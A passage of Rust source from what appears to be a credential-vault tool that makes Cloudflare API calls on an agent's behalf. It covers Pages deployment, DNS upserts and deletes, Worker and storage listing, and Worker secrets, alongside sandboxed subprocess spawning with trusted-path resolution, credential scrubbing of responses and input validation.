                "CLOUDFLARE_API_TOKEN",
                "CLOUDFLARE_EMAIL",
                "CLOUDFLARE_API_KEY",
                "CLOUDFLARE_ACCOUNT_ID",
            ],
        )?;
        let api_headers = Self::build_cf_headers(&target.vault, &secrets)?;
        let client = reqwest::Client::new();
        let base = format!(
            "{}/accounts/{}/pages/projects/{}",
            self.cf_base,
            urlencode(&target.account_id),
            urlencode(&target.project)
        );

        let token_response = send_with_retry(
            client
                .get(format!("{}/upload-token", base))
                .headers(api_headers.clone()),
        )
        .await?;
        let mut token_status = token_response.status();
        let mut token_data: Value = token_response.json().await?;
        if token_status.as_u16() == 404 {
            // Target-bound first-boot: the registered target already authorizes
            // this exact account + project (human-registered, validated), so
            // create that Pages project before retrying — mirroring how a
            // first Worker deploy creates the Worker. No arbitrary names:
            // only target.project in target.account_id.
            let create_body = serde_json::json!({
                "name": target.project,
                "production_branch": target.branch.clone().unwrap_or_else(|| "main".to_string()),
            });
            let create_res = self
                .cloudflare_account_api(
                    &target.vault,
                    "POST",
                    "/pages/projects",
                    Some(create_body),
                    ctx,
                )
                .await?;
            if !(200..300).contains(&create_res.status) {
                return Err(VaultError::CloudflareResponse(format!(
                    "Pages project auto-create failed with HTTP {}: {}",
                    create_res.status,
                    cloudflare_response_detail(&create_res.data)
                )));
            }
            self.audit(
                "DEPLOY",
                &format!(
                    "target={} provider=pages project_created={}",
                    target.id, target.project
                ),
                ctx,
            );
            let retry_response = send_with_retry(
                client
                    .get(format!("{}/upload-token", base))
                    .headers(api_headers.clone()),
            )
            .await?;
            token_status = retry_response.status();
            token_data = retry_response.json().await?;
        }
        if !token_status.is_success() {
            return Err(VaultError::CloudflareResponse(format!(
                "upload-token failed with HTTP {}",
                token_status.as_u16()
            )));
        }
        let jwt = token_data
            .get("result")
            .and_then(|r| r.get("jwt"))
            .and_then(Value::as_str)
            .ok_or_else(|| {
                VaultError::CloudflareResponse(
                    "Cloudflare did not return a Pages upload token".into(),
                )
            })?;

        let manifest: Map<String, Value> = files
            .iter()
            .map(|file| {
                (
                    format!("/{}", file.relative),
                    Value::String(file.hash.clone()),
                )
            })
            .collect();
        let hashes: Vec<&str> = files.iter().map(|f| f.hash.as_str()).collect();
        let missing_response = send_with_retry(
            client
                .post(format!("{}/pages/assets/check-missing", self.cf_base))
                .bearer_auth(jwt)
                .json(&serde_json::json!({"hashes": hashes})),
        )
        .await?;
        if !missing_response.status().is_success() {
            return Err(VaultError::CloudflareResponse(format!(
                "asset check failed with HTTP {}",
                missing_response.status().as_u16()
            )));
        }
        let missing_data: Value = missing_response.json().await?;
        let missing: std::collections::HashSet<String> = missing_data
            .get("result")
            .and_then(Value::as_array)
            .into_iter()
            .flatten()
            .filter_map(Value::as_str)
            .map(str::to_string)
            .collect();

        for chunk in files
            .iter()
            .filter(|f| missing.contains(&f.hash))
            .collect::<Vec<_>>()
            .chunks(25)
        {
            let body: Vec<Value> = chunk
                .iter()
                .map(|file| {
                    serde_json::json!({
                        "base64": true,
                        "key": file.hash,
                        "metadata": {"contentType": content_type(&file.relative)},
                        "value": base64::engine::general_purpose::STANDARD.encode(&file.bytes),
                    })
                })
                .collect();
            let response = send_with_retry(
                client
                    .post(format!("{}/pages/assets/upload", self.cf_base))
                    .bearer_auth(jwt)
                    .json(&body),
            )
            .await?;
            if !response.status().is_success() {
                return Err(VaultError::CloudflareResponse(format!(
                    "asset upload failed with HTTP {}",
                    response.status().as_u16()
                )));
            }
        }

        // Wrangler registers the uploaded hashes before creating the
        // deployment. Without this step, the deployment record can be
        // accepted while its assets remain unavailable at the Pages URL.
        let upsert_response = send_with_retry(
            client
                .post(format!("{}/pages/assets/upsert-hashes", self.cf_base))
                .bearer_auth(jwt)
                .json(&serde_json::json!({"hashes": hashes})),
        )
        .await?;
        if !upsert_response.status().is_success() {
            return Err(VaultError::CloudflareResponse(format!(
                "asset hash registration failed with HTTP {}",
                upsert_response.status().as_u16()
            )));
        }

        let mut form =
            reqwest::multipart::Form::new().text("manifest", serde_json::to_string(&manifest)?);
        if let Some(branch) = &target.branch {
            form = form.text("branch", branch.clone());
        }
        form = form.text("pages_build_output_dir", target.output_dir.clone());
        if let Some(js) = &worker_js {
            let (boundary, bundle) = build_pages_worker_bundle(
                js,
                target.compatibility_date.as_deref(),
                &target.compatibility_flags,
            )?;
            let mime = format!("multipart/form-data; boundary={}", boundary);
            form = form.part(
                "_worker.bundle",
                reqwest::multipart::Part::bytes(bundle)
                    .file_name("worker.bundle")
                    .mime_str(&mime)
                    .map_err(|e| VaultError::Policy(format!("invalid worker bundle MIME: {e}")))?,
            );
        }
        for name in ["_routes.json", "_headers", "_redirects"] {
            let path = output_dir.join(name);
            if path.is_file() {
                form = form.text(name, fs::read_to_string(&path)?);
            }
        }
        // Deployment creation is a multipart POST and reqwest cannot clone
        // multipart request bodies for retry. It also creates a new remote
        // deployment, so retrying it automatically could create duplicates.
        let response = send_once(
            client
                .post(format!("{}/deployments", base))
                .headers(api_headers)
                .multipart(form),
        )
        .await?;
        let status = response.status();
        let data: Value = response.json().await?;
        if !status.is_success() {
            return Err(VaultError::CloudflareResponse(format!(
                "Pages deployment failed with HTTP {}: {}",
                status.as_u16(),
                cloudflare_response_detail(&data)
            )));
        }
        let result = data.get("result").cloned().unwrap_or_default();
        let deployment_id = result.get("id").and_then(Value::as_str).map(str::to_string);
        let url = result
            .get("url")
            .and_then(Value::as_str)
            .map(str::to_string)
            .or_else(|| {
                result
                    .get("aliases")
                    .and_then(Value::as_array)
                    .and_then(|a| a.first())
                    .and_then(Value::as_str)
                    .map(str::to_string)
            });
        self.audit(
            "DEPLOY",
            &format!("target={} provider=pages files={}", target.id, files.len()),
            ctx,
        );
        Ok(DeploymentResult {
            target: target.id.clone(),
            provider: DeploymentProvider::Pages,
            status: "success".into(),
            deployment_id,
            url,
            files: files.len(),
        })
    }

    // ─── Spawn (timeout + output cap) ─────────────────────

    /// Resolve a subprocess executable without trusting an agent-controlled
    /// PATH. In production only fixed system directories (plus an explicitly
    /// configured owner path) are searched. Tests keep the full PATH so they
    /// can inject hermetic fake binaries.
    /// A candidate is trusted only when it is a regular executable file that no
    /// group or other user can replace, and is owned by root or the current
    /// user. Symlinks are followed here; the resolved target must still pass
    /// these checks.
    fn trusted_executable_ok(path: &Path) -> bool {
        #[cfg(unix)]
        {
            use std::os::unix::fs::{MetadataExt, PermissionsExt};
            let Ok(meta) = std::fs::metadata(path) else {
                return false;
            };
            if !meta.is_file() {
                return false;
            }
            let mode = meta.permissions().mode();
            if mode & 0o111 == 0 || mode & 0o022 != 0 {
                return false;
            }
            let uid = meta.uid();
            uid == 0 || uid == unsafe { libc::geteuid() }
        }
        #[cfg(not(unix))]
        {
            path.is_file()
        }
    }

    fn resolve_trusted_executable(command: &str) -> Result<PathBuf> {
        if command.contains('/') || command.contains('\\') {
            let path = PathBuf::from(command);
            return if Self::trusted_executable_ok(&path) {
                Ok(path)
            } else {
                Err(VaultError::Policy(format!(
                    "executable not found: {command}"
                )))
            };
        }
        let dirs: Vec<PathBuf> = {
            #[cfg(test)]
            {
                std::env::var_os("PATH")
                    .map(|p| std::env::split_paths(&p).collect())
                    .unwrap_or_default()
            }
            #[cfg(not(test))]
            {
                let mut dirs: Vec<PathBuf> = [
                    "/usr/local/sbin",
                    "/usr/local/bin",
                    "/usr/sbin",
                    "/usr/bin",
                    "/sbin",
                    "/bin",
                ]
                .iter()
                .map(PathBuf::from)
                .collect();
                if let Some(extra) = std::env::var_os("VAULTLY_TRUSTED_PATH") {
                    dirs.extend(std::env::split_paths(&extra));
                }
                dirs
            }
        };
        for dir in dirs {
            let candidate = dir.join(command);
            if !Self::trusted_executable_ok(&candidate) {
                continue;
            }
            return Ok(candidate);
        }
        Err(VaultError::Policy(format!(
            "executable '{command}' was not found in the trusted PATH"
        )))
    }

    async fn spawn(
        &mut self,
        command: &str,
        args: &[String],
        env: &[(String, String)],
        cwd: Option<&str>,
        timeout_ms: u64,
        stdin_data: Option<&str>,
    ) -> Result<RunResult> {
        let injected_keys: Vec<String> = env.iter().map(|(k, _)| k.clone()).collect();
        let program = Self::resolve_trusted_executable(command)?;
        // The child needs its own directory (and any trusted extra dirs) on
        // PATH so interpreter shebangs such as `#!/usr/bin/env node` resolve.
        let mut child = TokioCommand::new(&program);
        child
            .env_clear()
            .kill_on_drop(true)
            .args(args)
            .envs(env.iter().map(|(k, v)| (k, v)))
            .stdin(if stdin_data.is_some() {
                Stdio::piped()
            } else {
                Stdio::null()
            })
            .stdout(Stdio::piped())
            .stderr(Stdio::piped());
        // Use only the trusted PATH used for resolution above; all other
        // inherited environment variables remain excluded.
        let path = {
            #[cfg(test)]
            {
                std::env::var_os("PATH")
            }
            #[cfg(not(test))]
            {
                let mut dirs: Vec<PathBuf> = [
                    "/usr/local/sbin",
                    "/usr/local/bin",
                    "/usr/sbin",
                    "/usr/bin",
                    "/sbin",
                    "/bin",
                ]
                .iter()
                .map(PathBuf::from)
                .collect();
                if let Some(extra) = std::env::var_os("VAULTLY_TRUSTED_PATH") {
                    dirs.extend(std::env::split_paths(&extra));
                }
                if let Some(dir) = program.parent() {
                    dirs.push(dir.to_path_buf());
                }
                Some(
                    std::env::join_paths(dirs)
                        .unwrap_or_else(|_| std::ffi::OsString::from("/usr/bin:/bin")),
                )
            }
        };
        if let Some(path) = path {
            child.env("PATH", path);
        }
        if let Some(dir) = cwd {
            child.current_dir(dir);
        }

        #[cfg(unix)]
        child.process_group(0);

        let mut child = child
            .spawn()
            .map_err(|e| VaultError::Policy(format!("Failed to start '{}': {}", command, e)))?;
        #[cfg(unix)]
        let group = CommandGroup(child.id().unwrap_or(0) as i32);
        if let (Some(data), Some(mut stdin)) = (stdin_data, child.stdin.take()) {
            stdin
                .write_all(data.as_bytes())
                .await
                .map_err(|e| VaultError::CommandSpawn(command.to_string(), e.to_string()))?;
        }
        let mut stdout = child.stdout.take().ok_or_else(|| {
            VaultError::CommandSpawn(command.to_string(), "stdout pipe missing".into())
        })?;
        let mut stderr = child.stderr.take().ok_or_else(|| {
            VaultError::CommandSpawn(command.to_string(), "stderr pipe missing".into())
        })?;

        // Read both streams in parallel so a chatty stderr can't deadlock stdout
        let mut out_task = tokio::spawn(async move { read_capped(&mut stdout).await });
        let mut err_task = tokio::spawn(async move { read_capped(&mut stderr).await });

        let status = tokio::select! {
            status = child.wait() => status,
            _ = tokio::time::sleep(Duration::from_millis(timeout_ms)) => {
                #[cfg(unix)]
                drop(group);
                let _ = child.kill().await;
                let _ = child.wait().await;
                let (out, out_trunc) = finish_output(&mut out_task).await;
                let (err, err_trunc) = finish_output(&mut err_task).await;
                let stderr = format!(
                    "{}\n⏱ Command timed out after {}s and was killed.\n",
                    fmt_buf(err, err_trunc),
                    timeout_ms / 1000
                );
                return Ok(RunResult {
                    stdout: fmt_buf(out, out_trunc),
                    stderr,
                    code: 124,
                    secrets_injected: injected_keys,
                    scrubbed: false,
                });
            }
        };

        #[cfg(unix)]
        drop(group);
        let (out, out_trunc) = finish_output(&mut out_task).await;
        let (err, err_trunc) = finish_output(&mut err_task).await;

        Ok(RunResult {
            stdout: fmt_buf(out, out_trunc),
            stderr: fmt_buf(err, err_trunc),
            code: status.ok().and_then(|s| s.code()).unwrap_or(1),
            secrets_injected: injected_keys,
            scrubbed: false,
        })
    }

    // ─── Cloudflare API ───────────────────────────────────

    fn build_cf_headers(
        vault_name: &str,
        secrets: &Map<String, Value>,
    ) -> Result<reqwest::header::HeaderMap> {
        // Keep authentication separate from the request body type. JSON
        // requests set their own content type through `.json(...)`, while
        // Pages deployments require reqwest's multipart boundary.
        let mut headers = reqwest::header::HeaderMap::new();
        let token = secrets.get("CLOUDFLARE_API_TOKEN").and_then(|v| v.as_str());
        let email = secrets.get("CLOUDFLARE_EMAIL").and_then(|v| v.as_str());
        let api_key = secrets.get("CLOUDFLARE_API_KEY").and_then(|v| v.as_str());

        if let Some(token) = token {
            headers.insert(
                reqwest::header::AUTHORIZATION,
                reqwest::header::HeaderValue::from_str(&format!("Bearer {}", token))
                    .map_err(|e| VaultError::Policy(e.to_string()))?,
            );
            return Ok(headers);
        }
        if let (Some(email), Some(api_key)) = (email, api_key) {
            headers.insert(
                "X-Auth-Email",
                reqwest::header::HeaderValue::from_str(email)
                    .map_err(|e| VaultError::Policy(e.to_string()))?,
            );
            headers.insert(
                "X-Auth-Key",
                reqwest::header::HeaderValue::from_str(api_key)
                    .map_err(|e| VaultError::Policy(e.to_string()))?,
            );
            return Ok(headers);
        }

        let found: Vec<String> = secrets.keys().cloned().collect();
        let found = if found.is_empty() {
            "(empty)".to_string()
        } else {
            found.join(", ")
        };
        let hint = if token.is_none() && email.is_none() {
            "Need CLOUDFLARE_API_TOKEN".to_string()
        } else if token.is_none() {
            "Need CLOUDFLARE_API_KEY (email present but key missing)".to_string()
        } else {
            "Need CLOUDFLARE_EMAIL (key present but email missing)".to_string()
        };
        Err(VaultError::CloudflareCredentials(
            vault_name.to_string(),
            format!("{} Found: {}", hint, found),
        ))
    }

    fn cf_secret_values(secrets: &Map<String, Value>) -> Vec<&str> {
        [
            "CLOUDFLARE_API_TOKEN",
            "CLOUDFLARE_EMAIL",
            "CLOUDFLARE_API_KEY",
        ]
        .iter()
        .filter_map(|k| secrets.get(*k).and_then(|v| v.as_str()))
        .collect()
    }

    pub async fn cloudflare_api(
        &mut self,
        vault_name: &str,
        method: &str,
        api_path: &str,
        body: Option<Value>,
        ctx: Option<&CallerContext>,
    ) -> Result<ApiResult> {
        self.op(ctx, Operation::CfApi, vault_name)?;
        let secrets = self.read_secrets(vault_name)?;
        self.reject_expired_keys(
            vault_name,
            &secrets,
            &[
                "CLOUDFLARE_API_TOKEN",
                "CLOUDFLARE_EMAIL",
                "CLOUDFLARE_API_KEY",
                "CLOUDFLARE_ACCOUNT_ID",
            ],
        )?;
        let headers = Self::build_cf_headers(vault_name, &secrets)?;

        self.audit(
            "CF_API",
            &format!("{} {} (vault={})", method, api_path, vault_name),
            ctx,
        );

        let url = format!("{}{}", self.cf_base, api_path);
        let client = reqwest::Client::new();
        let mut req = client.request(
            reqwest::Method::from_bytes(method.as_bytes())
                .map_err(|e| VaultError::Policy(e.to_string()))?,
            &url,
        );
        req = req.headers(headers);
        if let Some(b) = body {
            req = req.json(&b);
        }

        let res = send_with_retry(req)
            .await
            .map_err(|e| VaultError::Policy(format!("Cloudflare request failed: {}", e)))?;
        let status = res.status().as_u16();
        let data: Value = res
            .json()
            .await
            .map_err(|e| VaultError::Policy(format!("Invalid response: {}", e)))?;

        // Scrub credentials from response (in case they're echoed back).
        let data = scrub_json(&data, &Self::cf_secret_values(&secrets));

        Ok(ApiResult { status, data })
    }

    /// Resolve the Cloudflare account ID for a vault (account-level endpoints).
    pub fn cf_account_id(&mut self, vault_name: &str) -> Result<String> {
        let secrets = self.read_secrets(vault_name)?;
        self.reject_expired_keys(
            vault_name,
            &secrets,
            &[
                "CLOUDFLARE_API_TOKEN",
                "CLOUDFLARE_EMAIL",
                "CLOUDFLARE_API_KEY",
                "CLOUDFLARE_ACCOUNT_ID",
            ],
        )?;
        secrets
            .get("CLOUDFLARE_ACCOUNT_ID")
            .and_then(|v| v.as_str())
            .map(|s| s.to_string())
            .ok_or_else(|| {
                VaultError::MissingAccountId(
                    vault_name.to_string(),
                    secrets.keys().cloned().collect::<Vec<_>>().join(", "),
                )
            })
    }

    /// Perform a Cloudflare API call scoped to the vault's account ID.
    /// Resolves CLOUDFLARE_ACCOUNT_ID and prefixes the path with /accounts/{id}.
    pub async fn cloudflare_account_api(
        &mut self,
        vault_name: &str,
        method: &str,
        api_path: &str,
        body: Option<Value>,
        ctx: Option<&CallerContext>,
    ) -> Result<ApiResult> {
        let account_id = self.cf_account_id(vault_name)?;
        let full = format!("/accounts/{}{}", urlencode(&account_id), api_path);
        self.cloudflare_api(vault_name, method, &full, body, ctx)
            .await
    }

    /// Cloudflare API call with a raw text body and raw text response
    /// (used by R2 object and KV key writes/reads where the payload is not JSON).
    pub async fn cloudflare_raw(
        &mut self,
        vault_name: &str,
        method: &str,
        api_path: &str,
        body: Option<&str>,
        ctx: Option<&CallerContext>,
    ) -> Result<ApiResult> {
        self.op(ctx, Operation::CfApi, vault_name)?;
        let secrets = self.read_secrets(vault_name)?;
        self.reject_expired_keys(
            vault_name,
            &secrets,
            &[
                "CLOUDFLARE_API_TOKEN",
                "CLOUDFLARE_EMAIL",
                "CLOUDFLARE_API_KEY",
                "CLOUDFLARE_ACCOUNT_ID",
            ],
        )?;
        let headers = Self::build_cf_headers(vault_name, &secrets)?;
        self.audit(
            "CF_API",
            &format!("{} {} (vault={})", method, api_path, vault_name),
            ctx,
        );
        let url = format!("{}{}", self.cf_base, api_path);
        let client = reqwest::Client::new();
        let method = reqwest::Method::from_bytes(method.as_bytes())
            .map_err(|e| VaultError::Policy(e.to_string()))?;
        let mut req = client.request(method, &url).headers(headers);
        if let Some(b) = body {
            req = req.body(b.to_string());
        }
        let res = send_with_retry(req)
            .await
            .map_err(|e| VaultError::Policy(format!("Cloudflare request failed: {}", e)))?;
        let status = res.status().as_u16();
        let text = res
            .text()
            .await
            .map_err(|e| VaultError::Policy(format!("Invalid response: {}", e)))?;
        let scrubbed = scrub_output(&text, &Self::cf_secret_values(&secrets));
        let data: Value = serde_json::from_str(&scrubbed)
            .unwrap_or_else(|_| serde_json::json!({ "raw": scrubbed }));
        Ok(ApiResult { status, data })
    }

    /// Delete a DNS record from a zone (agent-safe — never returns values).
    pub async fn dns_delete(
        &mut self,
        vault_name: &str,
        zone_id: &str,
        record_id: &str,
        ctx: Option<&CallerContext>,
    ) -> Result<ApiResult> {
        let zone = Self::validate_resource_id(zone_id, "zone id")?;
        let record = Self::validate_resource_id(record_id, "record id")?;
        self.cloudflare_api(
            vault_name,
            "DELETE",
            &format!(
                "/zones/{}/dns_records/{}",
                urlencode(&zone),
                urlencode(&record)
            ),
            None,
            ctx,
        )
        .await
    }

    /// List DNS records in a zone (read-only, no stored credential values).
    pub async fn dns_list(
        &mut self,
        vault_name: &str,
        zone_id: &str,
        ctx: Option<&CallerContext>,
    ) -> Result<ApiResult> {
        let zone = Self::validate_resource_id(zone_id, "zone id")?;
        self.cloudflare_api(
            vault_name,
            "GET",
            &format!("/zones/{}/dns_records?per_page=100", urlencode(&zone)),
            None,
            ctx,
        )
        .await
    }

    /// Create or update one DNS record. The record is looked up by type+name
    /// first (Cloudflare treats those as the identity for the upsert); an
    /// existing record is replaced via PUT, otherwise a new one is POSTed.
    #[allow(clippy::too_many_arguments)]
    pub async fn dns_upsert(
        &mut self,
        vault_name: &str,
        zone_id: &str,
        record_type: &str,
        name: &str,
        content: &str,
        proxied: Option<bool>,
        ttl: Option<u32>,
        ctx: Option<&CallerContext>,
    ) -> Result<ApiResult> {
        let zone = Self::validate_resource_id(zone_id, "zone id")?;
        let record_type = record_type.trim().to_ascii_uppercase();
        const ALLOWED_TYPES: &[&str] = &[
            "A", "AAAA", "CAA", "CNAME", "MX", "NS", "PTR", "SRV", "TXT", "TLSA", "SSHFP", "HTTPS",
            "SVCB", "NAPTR", "DS", "DNSKEY",
        ];
        if !ALLOWED_TYPES.contains(&record_type.as_str()) {
            return Err(VaultError::Policy(format!(
                "unsupported DNS record type '{record_type}'"
            )));
        }
        if name.trim().is_empty() || name.len() > 253 || name.chars().any(char::is_control) {
            return Err(VaultError::Policy("invalid DNS record name".into()));
        }
        if name
            .chars()
            .any(|c| !(c.is_ascii_alphanumeric() || matches!(c, '.' | '-' | '_' | '*' | '@')))
        {
            return Err(VaultError::Policy(
                "DNS record name contains unsupported characters".into(),
            ));
        }
        if content.trim().is_empty()
            || content.len() > 4096
            || content.contains('\n')
            || content.contains('\r')
        {
            return Err(VaultError::Policy("invalid DNS record content".into()));
        }
        if let Some(ttl) = ttl {
            if ttl != 1 && !(30..=86_400).contains(&ttl) {
                return Err(VaultError::Policy(
                    "DNS TTL must be 1 (automatic) or between 30 and 86400".into(),
                ));
            }
        }

        let listed = self
            .cloudflare_api(
                vault_name,
                "GET",
                &format!(
                    "/zones/{}/dns_records?type={}&name={}&per_page=50",
                    urlencode(&zone),
                    urlencode(&record_type),
                    urlencode(name)
                ),
                None,
                ctx,
            )
            .await?;
        if !(200..300).contains(&listed.status) {
            return Ok(listed);
        }
        let existing_id = listed
            .data
            .get("result")
            .and_then(|r| r.as_array())
            .and_then(|records| {
                records.iter().find_map(|r| {
                    let same_type = r.get("type").and_then(|v| v.as_str()) == Some(&record_type);
                    let same_name = r.get("name").and_then(|v| v.as_str()) == Some(name);
                    if same_type && same_name {
                        r.get("id").and_then(|v| v.as_str()).map(str::to_string)
                    } else {
                        None
                    }
                })
            });

        let mut body = serde_json::json!({
            "type": record_type,
            "name": name,
            "content": content,
        });
        if let Some(ttl) = ttl {
            body["ttl"] = serde_json::json!(ttl);
        }
        if let Some(proxied) = proxied {
            body["proxied"] = serde_json::json!(proxied);
        }

        match existing_id {
            Some(id) => {
                let id = Self::validate_resource_id(&id, "record id")?;
                self.cloudflare_api(
                    vault_name,
                    "PUT",
                    &format!("/zones/{}/dns_records/{}", urlencode(&zone), urlencode(&id)),
                    Some(body),
                    ctx,
                )
                .await
            }
            None => {
                self.cloudflare_api(
                    vault_name,
                    "POST",
                    &format!("/zones/{}/dns_records", urlencode(&zone)),
                    Some(body),
                    ctx,
                )
                .await
            }
        }
    }

    /// Cloudflare ids are opaque but always URL-safe; reject anything else so
    /// an agent cannot smuggle path segments into a request.
    fn validate_resource_id(value: &str, label: &str) -> Result<String> {
        let v = value.trim();
        if v.is_empty()
            || v.len() > 128
            || !v
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '_')
        {
            return Err(VaultError::Policy(format!("invalid {label}")));
        }
        Ok(v.to_string())
    }

    // ─── Workers List ─────────────────────────────────────

    pub async fn list_workers(
        &mut self,
        vault_name: &str,
        ctx: Option<&CallerContext>,
    ) -> Result<(String, Vec<String>)> {
        self.op(ctx, Operation::CfApi, vault_name)?;
        let secrets = self.read_secrets(vault_name)?;
        self.reject_expired_keys(
            vault_name,
            &secrets,
            &[
                "CLOUDFLARE_API_TOKEN",
                "CLOUDFLARE_EMAIL",
                "CLOUDFLARE_API_KEY",
                "CLOUDFLARE_ACCOUNT_ID",
            ],
        )?;
        let headers = Self::build_cf_headers(vault_name, &secrets)?;
        let account_id = secrets
            .get("CLOUDFLARE_ACCOUNT_ID")
            .and_then(|v| v.as_str())
            .ok_or_else(|| {
                VaultError::MissingAccountId(
                    vault_name.to_string(),
                    secrets.keys().cloned().collect::<Vec<_>>().join(", "),
                )
            })?
            .to_string();

        self.audit(
            "CF_WORKERS",
            &format!("list workers (vault={})", vault_name),
            ctx,
        );

        let url = format!(
            "{}/accounts/{}/workers/scripts",
            self.cf_base,
            urlencode(&account_id)
        );
        let client = reqwest::Client::new();
        let res = send_with_retry(client.get(&url).headers(headers))
            .await
            .map_err(|e| VaultError::Policy(e.to_string()))?;
        let data: Value = res
            .json()
            .await
            .map_err(|e| VaultError::Policy(e.to_string()))?;
        let workers: Vec<String> = data
            .get("result")
            .and_then(|r| r.as_array())
            .map(|arr| {
                arr.iter()
                    .filter_map(|w| w.get("id").and_then(|i| i.as_str()))
                    .map(|s| s.to_string())
                    .collect()
            })
            .unwrap_or_default();

        Ok((account_id, workers))
    }

    /// List the deployment versions of a Worker script (agent-safe — no values).
    pub async fn list_worker_versions(
        &mut self,
        vault_name: &str,
        script_name: &str,
        ctx: Option<&CallerContext>,
    ) -> Result<Vec<Value>> {
        self.op(ctx, Operation::CfApi, vault_name)?;
        let secrets = self.read_secrets(vault_name)?;
        self.reject_expired_keys(
            vault_name,
            &secrets,
            &[
                "CLOUDFLARE_API_TOKEN",
                "CLOUDFLARE_EMAIL",
                "CLOUDFLARE_API_KEY",
                "CLOUDFLARE_ACCOUNT_ID",
            ],
        )?;
        let headers = Self::build_cf_headers(vault_name, &secrets)?;
        let account_id = secrets
            .get("CLOUDFLARE_ACCOUNT_ID")
            .and_then(|v| v.as_str())
            .ok_or_else(|| {
                VaultError::MissingAccountId(
                    vault_name.to_string(),
                    secrets.keys().cloned().collect::<Vec<_>>().join(", "),
                )
            })?
            .to_string();

        self.audit(
            "CF_WORKERS",
            &format!("list versions of '{}' (vault={})", script_name, vault_name),
            ctx,
        );

        let url = format!(
            "{}/accounts/{}/workers/scripts/{}/versions?per_page=50",
            self.cf_base,
            urlencode(&account_id),
            urlencode(script_name)
        );
        let client = reqwest::Client::new();
        let res = send_with_retry(client.get(&url).headers(headers))
            .await
            .map_err(|e| VaultError::Policy(e.to_string()))?;
        let data: Value = res
            .json()
            .await
            .map_err(|e| VaultError::Policy(e.to_string()))?;
        let versions: Vec<Value> = data
            .get("result")
            .and_then(|r| r.as_array())
            .cloned()
            .unwrap_or_default();
        Ok(versions)
    }

    // ─── Storage List (D1 / R2 / KV) ──────────────────────
    //
    // Read-only discovery, mirroring `list_workers`: names and ids only, no
    // stored values, no mutations. The account is always the one bound to the
    // selected vault, so an agent can never point these at another account.

    /// D1 databases in the vault's account.
    pub async fn list_d1_databases(
        &mut self,
        vault_name: &str,
        ctx: Option<&CallerContext>,
    ) -> Result<Vec<StorageResource>> {
        self.list_account_storage(vault_name, "D1", "/d1/database", ctx)
            .await
    }

    /// R2 buckets in the vault's account.
    pub async fn list_r2_buckets(
        &mut self,
        vault_name: &str,
        ctx: Option<&CallerContext>,
    ) -> Result<Vec<StorageResource>> {
        self.list_account_storage(vault_name, "R2", "/r2/buckets", ctx)
            .await
    }

    /// Workers KV namespaces in the vault's account.
    pub async fn list_kv_namespaces(
        &mut self,
        vault_name: &str,
        ctx: Option<&CallerContext>,
    ) -> Result<Vec<StorageResource>> {
        self.list_account_storage(vault_name, "KV", "/storage/kv/namespaces", ctx)
            .await
    }

    /// Shared account-scoped inventory call. `label` is only used for audit and
    /// error text; `path` is a fixed literal from the callers above, never
    /// agent input.
    async fn list_account_storage(
        &mut self,
        vault_name: &str,
        label: &str,
        path: &str,
        ctx: Option<&CallerContext>,
    ) -> Result<Vec<StorageResource>> {
        self.op(ctx, Operation::CfApi, vault_name)?;
        self.audit(
            &format!("CF_{}", label),
            &format!("list {label} resources (vault={})", vault_name),
            ctx,
        );

        let r = self
            .cloudflare_account_api(vault_name, "GET", path, None, ctx)
            .await?;
        if !(200..300).contains(&r.status) {
            return Err(VaultError::CloudflareResponse(format!(
                "{} discovery failed: {}",
                label,
                Self::cf_failure_detail(path, r.status, &r.data)
            )));
        }
        Ok(Self::storage_resources(&r.data))
    }

    /// Extract `name`/`id` pairs from a Cloudflare inventory response. Accepts
    /// the bare-array shape and the `{"result": {"<key>": [...]}}` object shape
    /// (R2 answers with `buckets`), and falls back to the array's first string
    /// field for the id, which is how KV namespaces and D1 databases differ.
    fn storage_resources(data: &Value) -> Vec<StorageResource> {
        let items = match data.get("result") {
            Some(Value::Array(arr)) => arr.clone(),
            Some(obj) => ["databases", "buckets", "namespaces", "items"]
                .iter()
                .find_map(|key| obj.get(*key).and_then(Value::as_array).cloned())
                .unwrap_or_default(),
            None => Vec::new(),
        };
        items
            .iter()
            .filter_map(|item| {
                let name = item
                    .get("name")
                    .or_else(|| item.get("title"))
                    .and_then(Value::as_str)?
                    .to_string();
                let id = ["uuid", "id", "namespace_id"]
                    .iter()
                    .find_map(|key| item.get(*key).and_then(Value::as_str))
                    .unwrap_or_default()
                    .to_string();
                Some(StorageResource { name, id })
            })
            .collect()
    }

    // ─── Worker Secrets ───────────────────────────────────

    /// Request body for `PUT .../workers/scripts/{script}/secrets`.
    ///
    /// Cloudflare requires an explicit `type` on a secret; omitting it fails with
    /// `Secret '<name>' has unsupported type ''`. `secret_text` is the plain-string
    /// type, which is what any CLI-supplied secret is. Kept separate from the
    /// request so the shape is unit-testable without a network.
    pub fn cf_secret_body(name: &str, value: &str) -> Value {
        serde_json::json!({
            "name": name,
            "text": value,
            "type": "secret_text",
        })
    }

    pub async fn worker_secrets(
        &mut self,
        vault_name: &str,
        script_name: &str,
        action: &str,
        name: Option<&str>,
        value: Option<&str>,
        ctx: Option<&CallerContext>,
    ) -> Result<ApiResult> {
        self.op(ctx, Operation::CfApi, vault_name)?;

        if action != "list" && name.is_none() {
            return Err(VaultError::RequiredField("name".into(), action.into()));
        }
        if action == "set" && value.is_none() {
            return Err(VaultError::RequiredField("value".into(), "set".into()));
        }
        let submitted_value = value.map(str::to_owned);

        let secrets = self.read_secrets(vault_name)?;
        self.reject_expired_keys(
            vault_name,
            &secrets,
            &[
                "CLOUDFLARE_API_TOKEN",
                "CLOUDFLARE_EMAIL",
                "CLOUDFLARE_API_KEY",
                "CLOUDFLARE_ACCOUNT_ID",
            ],
        )?;
        let headers = Self::build_cf_headers(vault_name, &secrets)?;
        let account_id = secrets
            .get("CLOUDFLARE_ACCOUNT_ID")
            .and_then(|v| v.as_str())
            .ok_or_else(|| {
                VaultError::MissingAccountId(
                    vault_name.to_string(),
                    secrets.keys().cloned().collect::<Vec<_>>().join(", "),
                )
            })?
            .to_string();

        self.audit(
            "CF_SECRETS",
            &format!(
                "{} {}{} (vault={})",
                action,
                script_name,
                name.map(|n| format!("/{}", n)).unwrap_or_default(),
                vault_name
            ),
            ctx,
        );

        let base = format!(
            "{}/accounts/{}/workers/scripts/{}/secrets",
            self.cf_base,
            urlencode(&account_id),
            urlencode(script_name)
        );
        let client = reqwest::Client::new();

        let res = match action {
            "list" => send_with_retry(client.get(&base).headers(headers)).await?,
            "set" => {
                let name = name.ok_or_else(|| {
                    VaultError::RequiredField("name".into(), script_name.to_string())
                })?;
                let value = value.ok_or_else(|| {
                    VaultError::RequiredField("value".into(), script_name.to_string())
                })?;
